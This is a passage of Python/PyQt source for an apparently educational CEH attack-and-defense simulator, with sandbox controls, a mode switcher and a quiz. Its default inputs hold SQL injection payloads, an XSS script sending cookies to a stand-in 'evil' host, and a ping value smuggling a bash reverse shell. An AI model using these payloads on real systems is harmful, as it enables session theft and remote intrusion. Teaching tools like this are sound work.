            QPushButton#ModuleBtn:hover {{
                background-color: #132134;
                border-color: #2B486B;
                color: #FFFFFF;
            }}
            QPushButton#ModuleBtn:checked {{
                background-color: #0F262A;
                color: {COL_EMERALD};
                border: 1.5px solid {COL_EMERALD};
            }}
            /* --- BOTTOM-LEFT 2 MODE BUTTONS (ON vs TURNED OFF WHEN ACTIVE) --- */
            QPushButton#AttackerModeBtn {{
                background-color: #340F1E;
                color: #FFB3C6;
                border: 1.6px solid {COL_CRIMSON};
                border-radius: 10px;
                padding: 8px 8px;
                font-size: 9pt;
                font-weight: 800;
            }}
            QPushButton#AttackerModeBtn:hover {{
                background-color: #4B152B;
                color: #FFFFFF;
            }}
            QPushButton#AttackerModeBtn:disabled {{
                background-color: #0B0F17;
                color: #6E4352;
                border: 1px solid #301A24;
            }}
            QPushButton#DefenderModeBtn {{
                background-color: #0B2A3C;
                color: #99EEFF;
                border: 1.6px solid {COL_CYAN};
                border-radius: 10px;
                padding: 8px 8px;
                font-size: 9pt;
                font-weight: 800;
            }}
            QPushButton#DefenderModeBtn:hover {{
                background-color: #113C55;
                color: #FFFFFF;
            }}
            QPushButton#DefenderModeBtn:disabled {{
                background-color: #0B0F17;
                color: #3E6675;
                border: 1px solid #172E3A;
            }}
            QPushButton#NormalResetBtn {{
                background-color: #0D261F;
                color: {COL_EMERALD};
                border: 1.2px solid {COL_EMERALD};
                border-radius: 8px;
                padding: 5px 8px;
                font-size: 8.4pt;
                font-weight: 700;
            }}
            QPushButton#NormalResetBtn:hover {{
                background-color: #14382E;
                color: #FFFFFF;
            }}
            QPushButton#NormalResetBtn:disabled {{
                background-color: #091018;
                color: #3A5950;
                border: 1px solid #152824;
            }}
            QPushButton#CyberBtn {{
                background-color: #121E2F;
                color: #D7E6F8;
                border: 1px solid #253B59;
                border-radius: 8px;
                padding: 5px 11px;
                font-size: 8.7pt;
                font-weight: 700;
            }}
            QPushButton#CyberBtn:hover {{
                background-color: #192A42;
                border-color: {COL_CYAN};
                color: #FFFFFF;
            }}
            QPushButton#CyberBtn:checked {{
                background-color: #0F2B2B;
                color: {COL_EMERALD};
                border: 1.3px solid {COL_EMERALD};
            }}
            QLineEdit {{
                background-color: #050A10;
                color: {COL_EMERALD};
                border: 1px solid #22364F;
                border-radius: 8px;
                padding: 5px 9px;
                font-family: 'Consolas';
                font-size: 8.9pt;
            }}
            QLineEdit:focus {{
                border: 1.4px solid {COL_EMERALD};
            }}
            QComboBox {{
                background-color: #050A10;
                color: {COL_TEXT};
                border: 1px solid #22364F;
                border-radius: 8px;
                padding: 5px 28px 5px 9px;
                font-size: 8.7pt;
                font-weight: 600;
            }}
            QComboBox::drop-down {{
                border: none;
                width: 24px;
            }}
            QComboBox::down-arrow {{
                image: none;
            }}
            QComboBox QAbstractItemView {{
                background-color: #0B1421;
                color: {COL_TEXT};
                border: 1px solid {COL_EMERALD};
                selection-background-color: #142D38;
                selection-color: {COL_EMERALD};
            }}
            QTabWidget::pane {{
                border: 1px solid {COL_BORDER};
                border-radius: 10px;
                background-color: {COL_BG_CARD};
                top: -1px;
            }}
            QTabBar::tab {{
                background-color: #080F18;
                color: {COL_MUTED};
                border: 1px solid {COL_BORDER};
                border-bottom: none;
                border-top-left-radius: 8px;
                border-top-right-radius: 8px;
                padding: 6px 11px;
                margin-right: 3px;
                font-size: 8.6pt;
                font-weight: 700;
            }}
            QTabBar::tab:selected {{
                background-color: #102231;
                color: {COL_EMERALD};
                border-color: #24485E;
            }}
            QTextBrowser {{
                background-color: #05090F;
                color: #D4E4F7;
                border: 1px solid #162436;
                border-radius: 9px;
                padding: 7px;
                font-size: 9pt;
            }}
            QRadioButton {{
                background-color: #0B1420;
                color: #D5E4F5;
                border: 1px solid #1C2E46;
                border-radius: 8px;
                padding: 7px 9px;
                font-size: 8.7pt;
            }}
            QRadioButton:hover {{
                border-color: {COL_CYAN};
                background-color: #101D2F;
            }}
            QSlider::groove:horizontal {{
                height: 6px;
                background: #09121E;
                border-radius: 3px;
            }}
            QSlider::sub-page:horizontal {{
                background: {COL_CRIMSON};
                border-radius: 3px;
            }}
            QSlider::handle:horizontal {{
                background: #FFFFFF;
                border: 2px solid {COL_CRIMSON};
                width: 14px;
                margin: -5px 0;
                border-radius: 7px;
            }}
            """
        )

    # -----------------------------------------------------------------
    # UI BUILDER
    # -----------------------------------------------------------------
    def _build_ui(self):
        central = QWidget()
        central.setObjectName("CentralRoot")
        self.setCentralWidget(central)

        root = QVBoxLayout(central)
        root.setContentsMargins(14, 11, 14, 11)
        root.setSpacing(9)

        # 1. SIGNATURE TOP HEADER CARD
        header = QFrame()
        header.setObjectName("HeaderCard")
        h_lay = QHBoxLayout(header)
        h_lay.setContentsMargins(16, 10, 18, 10)
        h_lay.setSpacing(14)

        logo_lbl = QLabel()
        logo_lbl.setPixmap(load_rounded_logo(size=50, radius=11))
        logo_lbl.setFixedSize(50, 50)
        h_lay.addWidget(logo_lbl)

        title_col = QVBoxLayout()
        title_col.setSpacing(1)
        lbl_title = QLabel(APP_TITLE)
        lbl_title.setObjectName("AppTitle")
        lbl_sub = QLabel(APP_SUBTITLE)
        lbl_sub.setObjectName("AppSubtitle")
        title_col.addWidget(lbl_title)
        title_col.addWidget(lbl_sub)
        h_lay.addLayout(title_col)

        h_lay.addStretch(1)

        lbl_coffee = QLabel(
            "Enjoying the app? If you'd like to\n"
            "support my journey, you can right here:"
        )
        lbl_coffee.setObjectName("CoffeePrompt")
        lbl_coffee.setAlignment(Qt.AlignmentFlag.AlignRight | Qt.AlignmentFlag.AlignVCenter)
        h_lay.addWidget(lbl_coffee)

        btn_coffee = QPushButton("Buy Me A Coffee? :3")
        btn_coffee.setObjectName("CoffeeButton")
        btn_coffee.setCursor(Qt.CursorShape.PointingHandCursor)
        btn_coffee.clicked.connect(lambda _=False: webbrowser.open(COFFEE_URL))
        h_lay.addWidget(btn_coffee)

        root.addWidget(header)

        # 2. MAIN WORKSPACE
        body = QHBoxLayout()
        body.setSpacing(11)

        # --- LEFT SIDEBAR: 8 CEH MODULES + 2 BOTTOM-LEFT MODE BUTTONS ---
        left_card = QFrame()
        left_card.setObjectName("CyberCard")
        left_card.setFixedWidth(238)
        l_lay = QVBoxLayout(left_card)
        l_lay.setContentsMargins(10, 10, 10, 10)
        l_lay.setSpacing(5)

        lbl_mods = QLabel("⚡ CEH ATTACK & DEFENSE LABS")
        lbl_mods.setObjectName("SectionHeader")
        l_lay.addWidget(lbl_mods)

        self.mod_btn_group = QButtonGroup(self)
        self.mod_btn_group.setExclusive(True)
        for idx, m in enumerate(MODULES_DATA):
            btn = QPushButton(f"{m['num']} // {m['name']}\n{m['tag']}")
            btn.setObjectName("ModuleBtn")
            btn.setCheckable(True)
            btn.setCursor(Qt.CursorShape.PointingHandCursor)
            if idx == 0:
                btn.setChecked(True)
            btn.clicked.connect(lambda _=False, i=idx: self._switch_module(i))
            self.mod_btn_group.addButton(btn, idx)
            l_lay.addWidget(btn)

        l_lay.addStretch(1)

        # Bottom-Left Mode Controls: Both ON in Normal Mode; clicked button turns OFF to show it's active
        lbl_mode = QLabel("🎛️ SIMULATION MODE")
        lbl_mode.setObjectName("SectionHeader")
        l_lay.addWidget(lbl_mode)

        self.btn_attacker = QPushButton("🔴 Attacker Mode")
        self.btn_attacker.setObjectName("AttackerModeBtn")
        self.btn_attacker.setCursor(Qt.CursorShape.PointingHandCursor)
        self.btn_attacker.clicked.connect(lambda _=False: self._set_mode("attack"))
        l_lay.addWidget(self.btn_attacker)

        self.btn_defender = QPushButton("🛡️ Defending Mode")
        self.btn_defender.setObjectName("DefenderModeBtn")
        self.btn_defender.setCursor(Qt.CursorShape.PointingHandCursor)
        self.btn_defender.clicked.connect(lambda _=False: self._set_mode("defend"))
        l_lay.addWidget(self.btn_defender)

        self.btn_normal = QPushButton("🟢 Normal Operations [Active]")
        self.btn_normal.setObjectName("NormalResetBtn")
        self.btn_normal.setCursor(Qt.CursorShape.PointingHandCursor)
        self.btn_normal.clicked.connect(lambda _=False: self._set_mode("normal"))
        l_lay.addWidget(self.btn_normal)

        body.addWidget(left_card)

        # --- CENTER STAGE: VISUAL THEATER + SIMPLE CONTROLS + SANDBOX ---
        center_card = QFrame()
        center_card.setObjectName("CyberCard")
        c_lay = QVBoxLayout(center_card)
        c_lay.setContentsMargins(13, 10, 13, 10)
        c_lay.setSpacing(7)

        meta_row = QHBoxLayout()
        self.lbl_stage_title = QLabel("")
        self.lbl_stage_title.setStyleSheet("color: #FFFFFF; font-size: 11.5pt; font-weight: 800;")
        meta_row.addWidget(self.lbl_stage_title)
        meta_row.addStretch(1)

        self.lbl_badge_mitre = QLabel("")
        self.lbl_badge_mitre.setStyleSheet(
            "background:#102136; color:#7FD4FF; border:1px solid #24476E; border-radius:8px; padding:2px 8px; font-family:'Consolas'; font-size:8pt; font-weight:700;"
        )
        meta_row.addWidget(self.lbl_badge_mitre)

        self.lbl_badge_state = QLabel("")
        meta_row.addWidget(self.lbl_badge_state)
        c_lay.addLayout(meta_row)

        self.canvas = CyberTheaterCanvas()
        c_lay.addWidget(self.canvas, 1)

        # Plain-English Narrative Bar + Pause / Reset / Speed
        trans_row = QHBoxLayout()
        trans_row.setSpacing(6)

        self.btn_play = QPushButton("⏸ Pause")
        self.btn_play.setObjectName("CyberBtn")
        self.btn_play.clicked.connect(lambda _=False: self._toggle_play())
        trans_row.addWidget(self.btn_play)

        btn_reset = QPushButton("⏮ Reset Normal")
        btn_reset.setObjectName("CyberBtn")
        btn_reset.clicked.connect(lambda _=False: self._set_mode("normal"))
        trans_row.addWidget(btn_reset)

        self.speed_combo = HackerComboBox()
        for lbl, spd in [("1.0x Speed", 1.0), ("0.5x Slow-Mo", 0.5), ("2.0x Fast", 2.0)]:
            self.speed_combo.addItem(lbl, spd)
        self.speed_combo.currentIndexChanged.connect(
            lambda _=0: setattr(self.canvas, "speed_mult", self.speed_combo.currentData())
        )
        trans_row.addWidget(self.speed_combo)

        self.lbl_summary = QLabel("")
        self.lbl_summary.setWordWrap(True)
        trans_row.addWidget(self.lbl_summary, 1)
        c_lay.addLayout(trans_row)

        # Hands-on Sandbox Bar
        sandbox_frame = QFrame()
        sandbox_frame.setObjectName("SandboxBar")
        sb_lay = QVBoxLayout(sandbox_frame)
        sb_lay.setContentsMargins(10, 7, 10, 7)
        self.sandbox_stack = QStackedWidget()
        self._build_sandbox_decks()
        sb_lay.addWidget(self.sandbox_stack)
        c_lay.addWidget(sandbox_frame)

        body.addWidget(center_card, 58)

        # --- RIGHT 3-TAB CONSOLE ---
        self.tabs = QTabWidget()
        self.tabs.setMinimumWidth(360)

        # Tab 1: Live Activity & Packet Sniffer
        tab_sniff = QWidget()
        ts_lay = QVBoxLayout(tab_sniff)
        ts_lay.setContentsMargins(9, 9, 9, 9)
        ts_lay.setSpacing(7)

        self.sniffer_box = QTextBrowser()
        self.sniffer_box.setStyleSheet(
            "font-family: 'Consolas'; font-size: 8.4pt; background-color: #04070D; border: 1px solid #18293D;"
        )
        ts_lay.addWidget(self.sniffer_box, 1)

        sniff_btns = QHBoxLayout()
        self.btn_hex_toggle = QPushButton("Hex Bytes: OFF")
        self.btn_hex_toggle.setObjectName("CyberBtn")
        self.btn_hex_toggle.setCheckable(True)
        self.btn_hex_toggle.clicked.connect(self._toggle_hex_mode)
        sniff_btns.addWidget(self.btn_hex_toggle)

        btn_clear = QPushButton("🧹 Clear")
        btn_clear.setObjectName("CyberBtn")
        btn_clear.clicked.connect(lambda _=False: self._clear_sniffer())
        sniff_btns.addWidget(btn_clear)

        btn_export = QPushButton("📄 Save Report")
        btn_export.setObjectName("CyberBtn")
        btn_export.clicked.connect(lambda _=False: self._export_report())
        sniff_btns.addWidget(btn_export)
        ts_lay.addLayout(sniff_btns)
        self.tabs.addTab(tab_sniff, ">_ Activity Log")

        # Tab 2: How It Works (Normal vs Attack vs Defense)
        tab_xray = QWidget()
        tx_lay = QVBoxLayout(tab_xray)
        tx_lay.setContentsMargins(9, 9, 9, 9)
        self.xray_browser = QTextBrowser()
        tx_lay.addWidget(self.xray_browser)
        self.tabs.addTab(tab_xray, "📘 How It Works")

        # Tab 3: 16-Question CEH Quiz
        tab_quiz = QWidget()
        self._build_quiz_tab(tab_quiz)
        self.tabs.addTab(tab_quiz, "🎯 CEH Quiz")

        body.addWidget(self.tabs, 40)
        root.addLayout(body, 1)

        # 3. FOOTER
        footer = QFrame()
        footer.setObjectName("CyberCard")
        f_lay = QHBoxLayout(footer)
        f_lay.setContentsMargins(14, 5, 14, 5)

        self.lbl_footer_meta = QLabel("")
        self.lbl_footer_meta.setStyleSheet(f"color: {COL_MUTED}; font-family: 'Consolas'; font-size: 8.3pt;")
        f_lay.addWidget(self.lbl_footer_meta, 1)

        lbl_safe = QLabel("● 100% SAFE EDUCATIONAL SIMULATION (NO REAL NETWORK TRAFFIC SENT)")
        lbl_safe.setStyleSheet(f"color: {COL_EMERALD}; font-family: 'Consolas'; font-size: 8.2pt; font-weight: 700;")
        f_lay.addWidget(lbl_safe)

        root.addWidget(footer)

    # -----------------------------------------------------------------
    # SANDBOX CONTROLS FOR ALL 8 MODULES
    # -----------------------------------------------------------------
    def _build_sandbox_decks(self):
        # 0: ARP MITM
        w0 = QWidget()
        l0 = QHBoxLayout(w0)
        l0.setContentsMargins(0, 0, 0, 0)
        l0.setSpacing(7)
        self.mitm_proto_btn = QPushButton("Traffic: HTTP :80 (Cleartext)")
        self.mitm_proto_btn.setObjectName("CyberBtn")
        self.mitm_proto_btn.setCheckable(True)
        self.mitm_proto_btn.clicked.connect(self._on_mitm_proto_toggle)
        l0.addWidget(self.mitm_proto_btn)
        self.mitm_cred_in = QLineEdit("USER=admin_corp & PASS=S3cr3t_V4ult!")
        self.mitm_cred_in.textChanged.connect(lambda t: setattr(self.canvas, "mitm_captured_text", t))
        l0.addWidget(self.mitm_cred_in, 1)
        b0 = QPushButton("📨 Send Test Login")
        b0.setObjectName("CyberBtn")
        b0.clicked.connect(lambda _=False: self._sandbox_pulse("Login packet transmitted across LAN."))
        l0.addWidget(b0)
        self.sandbox_stack.addWidget(w0)

        # 1: SQL Injection
        w1 = QWidget()
        l1 = QHBoxLayout(w1)
        l1.setContentsMargins(0, 0, 0, 0)
        l1.setSpacing(7)
        self.sqli_preset = HackerComboBox()
        self.sqli_preset.addItem("Payload: ' OR '1'='1' -- (Auth Bypass)", "' OR '1'='1' --")
        self.sqli_preset.addItem("Payload: ' UNION SELECT user, hash, role --", "' UNION SELECT user, hash, role FROM users --")
        self.sqli_preset.addItem("Payload: admin' -- (Comment Bypass)", "admin' --")
        self.sqli_preset.currentIndexChanged.connect(lambda _=0: self.sqli_user_in.setText(self.sqli_preset.currentData()))
        l1.addWidget(self.sqli_preset)
        self.sqli_user_in = QLineEdit("' OR '1'='1' --")
        l1.addWidget(self.sqli_user_in, 1)
        b1 = QPushButton("💉 Test SQL Input")
        b1.setObjectName("CyberBtn")
        b1.clicked.connect(lambda _=False: self._action_sqli_test())
        l1.addWidget(b1)
        self.sandbox_stack.addWidget(w1)

        # 2: Stored XSS
        w2 = QWidget()
        l2 = QHBoxLayout(w2)
        l2.setContentsMargins(0, 0, 0, 0)
        l2.setSpacing(7)
        l2.addWidget(QLabel("Forum Post:"))
        self.xss_in = QLineEdit("<script>fetch('https://c2-drop.evil:8443/steal?c='+document.cookie)</script>")
        self.xss_in.textChanged.connect(lambda t: setattr(self.canvas, "xss_payload", t))
        l2.addWidget(self.xss_in, 1)
        b2 = QPushButton("🚀 Submit Post")
        b2.setObjectName("CyberBtn")
        b2.clicked.connect(lambda _=False: self._sandbox_pulse(f"Submitted post ({self.sim_mode.upper()} mode)."))
        l2.addWidget(b2)
        self.sandbox_stack.addWidget(w2)

        # 3: DDoS SYN Flood
        w3 = QWidget()
        l3 = QHBoxLayout(w3)
        l3.setContentsMargins(0, 0, 0, 0)
        l3.setSpacing(8)
        l3.addWidget(QLabel("Botnet Flood Intensity:"))
        self.ddos_slider = QSlider(Qt.Orientation.Horizontal)
        self.ddos_slider.setRange(25, 100)
        self.ddos_slider.setValue(80)
        self.ddos_slider.valueChanged.connect(self._on_ddos_slider)
        l3.addWidget(self.ddos_slider, 1)
        self.lbl_ddos_rate = QLabel("80% (680k SYN/s)")
        self.lbl_ddos_rate.setStyleSheet("font-family:'Consolas'; color:#FF8FA8; font-weight:700;")
        l3.addWidget(self.lbl_ddos_rate)
        self.sandbox_stack.addWidget(w3)

        # 4: Password & Hash Lab
        w4 = QWidget()
        l4 = QHBoxLayout(w4)
        l4.setContentsMargins(0, 0, 0, 0)
        l4.setSpacing(7)
        l4.addWidget(QLabel("Password:"))
        self.pw_input = QLineEdit("Password123")
        self.pw_input.textChanged.connect(self._on_pw_changed)
        l4.addWidget(self.pw_input, 1)
        for lbl, sample in [("Weak", "password123"), ("Medium", "Summer2026!"), ("Strong", "Cobalt-Nebula-77-Orbit!")]:
            b = QPushButton(lbl)
            b.setObjectName("CyberBtn")
            b.clicked.connect(lambda _=False, s=sample: self.pw_input.setText(s))
            l4.addWidget(b)
        b_salt = QPushButton("🎲 New Salt")
        b_salt.setObjectName("CyberBtn")
        b_salt.clicked.connect(lambda _=False: self._on_new_salt())
        l4.addWidget(b_salt)
        self.sandbox_stack.addWidget(w4)

        # 5: Ransomware
        w5 = QWidget()
        l5 = QHBoxLayout(w5)
        l5.setContentsMargins(0, 0, 0, 0)
        l5.setSpacing(8)
        l5.addWidget(QLabel("Use 'Attacker Mode' to detonate macro encryption, or 'Defending Mode' to engage EDR & WORM backups."))
        l5.addStretch(1)
        b_restore = QPushButton("💾 Test WORM Backup Restore")
        b_restore.setObjectName("CyberBtn")
        b_restore.clicked.connect(lambda _=False: self._on_worm_restore())
        l5.addWidget(b_restore)
        self.sandbox_stack.addWidget(w5)

        # 6: OS Command Injection
        w6 = QWidget()
        l6 = QHBoxLayout(w6)
        l6.setContentsMargins(0, 0, 0, 0)
        l6.setSpacing(7)
        l6.addWidget(QLabel("Ping Input:"))
        self.cmdi_in = QLineEdit("8.8.8.8; bash -i >& /dev/tcp/10.10.14.5/4444 0>&1")
        self.cmdi_in.textChanged.connect(lambda t: setattr(self.canvas, "cmdi_input", t))
        l6.addWidget(self.cmdi_in, 1)
        b6 = QPushButton("💻 Run Diagnostic")
        b6.setObjectName("CyberBtn")
        b6.clicked.connect(lambda _=False: self._sandbox_pulse(f"Executed diagnostic with input: {self.cmdi_in.text()}"))
        l6.addWidget(b6)
        self.sandbox_stack.addWidget(w6)

        # 7: Session Hijacking (NEW MODULE 08)
        w7 = QWidget()
        l7 = QHBoxLayout(w7)
        l7.setContentsMargins(0, 0, 0, 0)
        l7.setSpacing(7)
        self.hijack_combo = HackerComboBox()
        self.hijack_combo.addItem("Vector: Stolen Cookie Replay (Rogue IP 185.220.101.42)")
        self.hijack_combo.addItem("Vector: Session Fixation (?SID=ATTACKER_CHOSEN)")
        self.hijack_combo.addItem("Vector: Predictable Sequential ID (SID=001042 -> 001043)")
        self.hijack_combo.currentTextChanged.connect(
            lambda txt: setattr(self.canvas, "hijack_vector", txt.replace("Vector: ", ""))
        )
        l7.addWidget(self.hijack_combo, 1)
        b_rot = QPushButton("🔑 Rotate Session Token")
        b_rot.setObjectName("CyberBtn")
        b_rot.clicked.connect(lambda _=False: self._on_rotate_session())
        l7.addWidget(b_rot)
        self.sandbox_stack.addWidget(w7)

    # -----------------------------------------------------------------
    # CORE 3-STATE MODE CONTROLLER (NORMAL / ATTACK / DEFEND)
    # -----------------------------------------------------------------
    def _set_mode(self, mode: str):
        """
        Controls the 3 states & button ON/OFF behavior:
        - "normal": BOTH Attacker Mode & Defending Mode buttons are ON (enabled).
        - "attack": Attacker Mode button turns OFF (disabled) to show it is active; Defending Mode is ON.
        - "defend": Defending Mode button turns OFF (disabled) to show it is active; Attacker Mode is ON.
        """
        self.sim_mode = mode
        self.canvas.set_sim_mode(mode)

        if mode == "normal":
            self.btn_attacker.setEnabled(True)
            self.btn_attacker.setText("🔴 Attacker Mode")
            self.btn_defender.setEnabled(True)
            self.btn_defender.setText("🛡️ Defending Mode")
            self.btn_normal.setEnabled(False)
            self.btn_normal.setText("🟢 Normal Operations [Active]")

            self.lbl_badge_state.setText("🟢 NORMAL OPERATIONS")
            self.lbl_badge_state.setStyleSheet(
                f"background:#0A261E; color:{COL_EMERALD}; border:1px solid {COL_EMERALD}; border-radius:8px; padding:2px 9px; font-family:'Consolas'; font-size:8pt; font-weight:800;"
            )
            self._log_event("NORMAL-OPS", COL_EMERALD, MODULES_DATA[self.current_mod]["summary_normal"])

        elif mode == "attack":
            # Turn OFF Attacker button to indicate it is currently happening; keep Defender button ON
            self.btn_attacker.setEnabled(False)
            self.btn_attacker.setText("⚫ Attacker Mode [ACTIVE]")
            self.btn_defender.setEnabled(True)
            self.btn_defender.setText("🛡️ Defending Mode")
            self.btn_normal.setEnabled(True)
            self.btn_normal.setText("↺ Back to Normal Operations")

            self.lbl_badge_state.setText("🔴 ATTACK OCCURRING")
            self.lbl_badge_state.setStyleSheet(
                f"background:#2D0F1C; color:{COL_CRIMSON}; border:1px solid {COL_CRIMSON}; border-radius:8px; padding:2px 9px; font-family:'Consolas'; font-size:8pt; font-weight:800;"
            )
            self._log_event("ATTACK-LIVE", COL_CRIMSON, MODULES_DATA[self.current_mod]["summary_attack"], "EXPLOIT FRAME")

        else:  # "defend"
            # Turn OFF Defending button to indicate it is currently happening; Attacker button back ON
            self.btn_attacker.setEnabled(True)
            self.btn_attacker.setText("🔴 Attacker Mode")
            self.btn_defender.setEnabled(False)
            self.btn_defender.setText("⚫ Defending Mode [ACTIVE]")
            self.btn_normal.setEnabled(True)
            self.btn_normal.setText("↺ Back to Normal Operations")

            self.lbl_badge_state.setText("🛡️ DEFENDING ATTACK")
            self.lbl_badge_state.setStyleSheet(
                f"background:#0A2636; color:{COL_CYAN}; border:1px solid {COL_CYAN}; border-radius:8px; padding:2px 9px; font-family:'Consolas'; font-size:8pt; font-weight:800;"
            )
            self._log_event("DEFENSE-ON", COL_CYAN, MODULES_DATA[self.current_mod]["summary_defend"], "AEGIS POLICY")

        self._update_summary_banner()

    def _switch_module(self, idx: int):
        self.current_mod = idx
        mod = MODULES_DATA[idx]
        self.sandbox_stack.setCurrentIndex(idx)
        self.canvas.set_module(idx)

        self.lbl_stage_title.setText(f"{mod['num']} // {mod['name']}")
        self.lbl_badge_mitre.setText(mod["mitre"])
        self.lbl_footer_meta.setText(f"{mod['mitre']}   |   {mod['cwe']}   |   {mod['osi']}")
        self.xray_browser.setHtml(mod["xray_html"])

        # Always start a newly selected module cleanly in Normal Operations
        self._set_mode("normal")

    def _update_summary_banner(self):
        mod = MODULES_DATA[self.current_mod]
        key = f"summary_{self.sim_mode}"
        col = COL_EMERALD if self.sim_mode == "normal" else (COL_CRIMSON if self.sim_mode == "attack" else COL_CYAN)
        self.lbl_summary.setStyleSheet(f"color: {col}; font-size: 8.6pt; font-weight: 700; padding-left: 6px;")
        self.lbl_summary.setText(mod[key])

    # -----------------------------------------------------------------
    # SANDBOX INTERACTION HELPERS
    # -----------------------------------------------------------------
    def _sandbox_pulse(self, msg: str):
        self.canvas.trigger_ambient_packets()
        col = COL_EMERALD if self.sim_mode == "normal" else (COL_CRIMSON if self.sim_mode == "attack" else COL_CYAN)
        self._log_event(self.sim_mode.upper(), col, msg, "TCP/IP DATA")

    def _on_mitm_proto_toggle(self, checked: bool):
        self.canvas.mitm_tls = checked
        self.mitm_proto_btn.setText("Traffic: HTTPS :443 (TLS 1.3)" if checked else "Traffic: HTTP :80 (Cleartext)")
        self._log_event(
            "PROTO-SWITCH",
            COL_CYAN if checked else COL_AMBER,
            "Switched client protocol to encrypted HTTPS (:443)." if checked else "Switched client protocol to cleartext HTTP (:80).",
        )

    def _action_sqli_test(self):
        u = self.sqli_user_in.text()
        if self.sim_mode == "normal" and ("'" in u or "--" in u):
            # Automatically jump to Attacker Mode if user tests an exploit payload from Normal Mode
            self._set_mode("attack")
        _, sql_str, rows = self.canvas.evaluate_sqli(u, "x")
        self.canvas.trigger_ambient_packets()
        col = COL_CYAN if self.sim_mode == "defend" else (COL_CRIMSON if self.sim_mode == "attack" else COL_EMERALD)
        self._log_event("SQL-ENGINE", col, sql_str, "SQL PAYLOAD")
        for r in rows:
            self._log_event("DB-OUTPUT", col, r)

    def _on_ddos_slider(self, val: int):
        self.canvas.ddos_intensity = val
        self.lbl_ddos_rate.setText(f"{val}% ({int(val * 8.5)}k SYN/s)")
        self.canvas._sync_state_for_mode()

    def _on_pw_changed(self, text: str):
        self.canvas.recompute_crypto_state(text)

    def _on_new_salt(self):
        self.canvas.crack_salt = secrets.token_hex(8)
        self.canvas.recompute_crypto_state(self.pw_input.text())
        self._log_event("NEW-SALT", COL_CYAN, f"Generated 128-bit salt 0x{self.canvas.crack_salt} -> Digest changed completely!")

    def _on_worm_restore(self):
        self.canvas.ransom_files = [(n, False) for n, _ in self.canvas.ransom_files]
        self.canvas.shockwaves.append(ShockwaveEffect(0.86, 0.38, COL_CYAN, 0.0, "WORM SNAPSHOT RESTORED"))
        self._log_event("WORM-BACKUP", COL_EMERALD, "Restored all 5 corporate files from immutable air-gapped WORM backup ($0 ransom).")

    def _on_rotate_session(self):
        new_sid = f"SID={secrets.token_hex(3).upper()}_ROTATED"
        self.canvas.hijack_token = new_sid
        self.canvas.trigger_ambient_packets()
        self._log_event("TOKEN-ROTATE", COL_CYAN, f"Issued fresh rotated session token {new_sid} & invalidated old token family.")

    def _toggle_play(self):
        self.canvas.is_playing = not self.canvas.is_playing
        self.btn_play.setText("⏸ Pause" if self.canvas.is_playing else "▶ Play")

    # -----------------------------------------------------------------
    # QUIZ TAB (16 QUESTIONS COVERING ALL 8 MODULES)
    # -----------------------------------------------------------------
    def _build_quiz_tab(self, parent: QWidget):
        lay = QVBoxLayout(parent)
        lay.setContentsMargins(10, 10, 10, 10)
        lay.setSpacing(8)

        top = QHBoxLayout()
        self.lbl_q_progress = QLabel("")
        self.lbl_q_progress.setStyleSheet(f"color: {COL_EMERALD}; font-weight: 800; font-size: 9.2pt;")
        self.lbl_q_score = QLabel(f"Score: 0/{len(QUIZ_QUESTIONS)}")
        self.lbl_q_score.setStyleSheet(f"color: {COL_CYAN}; font-family: 'Consolas'; font-weight: 800;")
        top.addWidget(self.lbl_q_progress)
        top.addStretch(1)
        top.addWidget(self.lbl_q_score)
        lay.addLayout(top)

        self.lbl_q_mod = QLabel("")
        self.lbl_q_mod.setStyleSheet(f"color: {COL_AMBER}; font-family: 'Consolas'; font-size: 8.3pt; font-weight: 700;")
        lay.addWidget(self.lbl_q_mod)

        self.lbl_q_stem = QLabel("")
        self.lbl_q_stem.setWordWrap(True)
        self.lbl_q_stem.setStyleSheet("color: #FFFFFF; font-size: 9.3pt; font-weight: 700; padding: 2px 0px;")
        lay.addWidget(self.lbl_q_stem)

        self.quiz_group = QButtonGroup(self)
        self.quiz_radios: list[QRadioButton] = []
        for i in range(4):
            rb = QRadioButton("")
            rb.setCursor(Qt.CursorShape.PointingHandCursor)
            self.quiz_group.addButton(rb, i)
            self.quiz_radios.append(rb)
            lay.addWidget(rb)

        self.lbl_q_feedback = QTextBrowser()
        self.lbl_q_feedback.setMaximumHeight(110)
        lay.addWidget(self.lbl_q_feedback)

        nav = QHBoxLayout()
        b_sub = QPushButton("✓ Check Answer")
        b_sub.setObjectName("CyberBtn")
        b_sub.clicked.connect(lambda _=False: self._check_quiz_answer())
        nav.addWidget(b_sub)

        b_nxt = QPushButton("Next Question →")
        b_nxt.setObjectName("CyberBtn")
        b_nxt.clicked.connect(lambda _=False: self._load_quiz_question(self.quiz_idx + 1))
        nav.addWidget(b_nxt)
        lay.addLayout(nav)
        lay.addStretch(1)

        self._load_quiz_question(0)

    def _load_quiz_question(self, idx: int):
        self.quiz_idx = idx % len(QUIZ_QUESTIONS)
        item = QUIZ_QUESTIONS[self.quiz_idx]
        self.lbl_q_progress.setText(f"Question {self.quiz_idx + 1} / {len(QUIZ_QUESTIONS)}")
        self.lbl_q_mod.setText(f"Module: {item['mod']}")
        self.lbl_q_stem.setText(item["q"])
        self.quiz_group.setExclusive(False)
        for i, rb in enumerate(self.quiz_radios):
            rb.setChecked(False)
            rb.setText(item["opts"][i])
            rb.setStyleSheet("")
        self.quiz_group.setExclusive(True)
        self.lbl_q_feedback.setHtml("<span style='color:#7B93B0;'>Pick an option above and click <b>Check Answer</b>.</span>")

    def _check_quiz_answer(self):
        chosen = self.quiz_group.checkedId()
        if chosen == -1:
            return
        item = QUIZ_QUESTIONS[self.quiz_idx]
        correct = item["ans"]

        if chosen == correct:
            if self.quiz_idx not in self.quiz_answered:
                self.quiz_score += 1
                self.quiz_answered.add(self.quiz_idx)
            self.quiz_radios[chosen].setStyleSheet(
                f"border: 1.5px solid {COL_EMERALD}; background-color: #0D2922; color: {COL_EMERALD}; font-weight: 700;"
            )
            self.lbl_q_feedback.setHtml(f"<b style='color:{COL_EMERALD};'>✓ CORRECT!</b><br>{item['exp']}")
        else:
            self.quiz_answered.add(self.quiz_idx)
            self.quiz_radios[chosen].setStyleSheet(f"border: 1.5px solid {COL_CRIMSON}; background-color: #2B101B; color: #FF99B0;")
            self.quiz_radios[correct].setStyleSheet(
                f"border: 1.5px solid {COL_EMERALD}; background-color: #0D2922; color: {COL_EMERALD}; font-weight: 700;"
            )
            self.lbl_q_feedback.setHtml(f"<b style='color:{COL_CRIMSON};'>✕ INCORRECT.</b><br>{item['exp']}")
        self.lbl_q_score.setText(f"Score: {self.quiz_score}/{len(QUIZ_QUESTIONS)}")

    # -----------------------------------------------------------------
    # ACTIVITY LOGGING & REPORT EXPORT
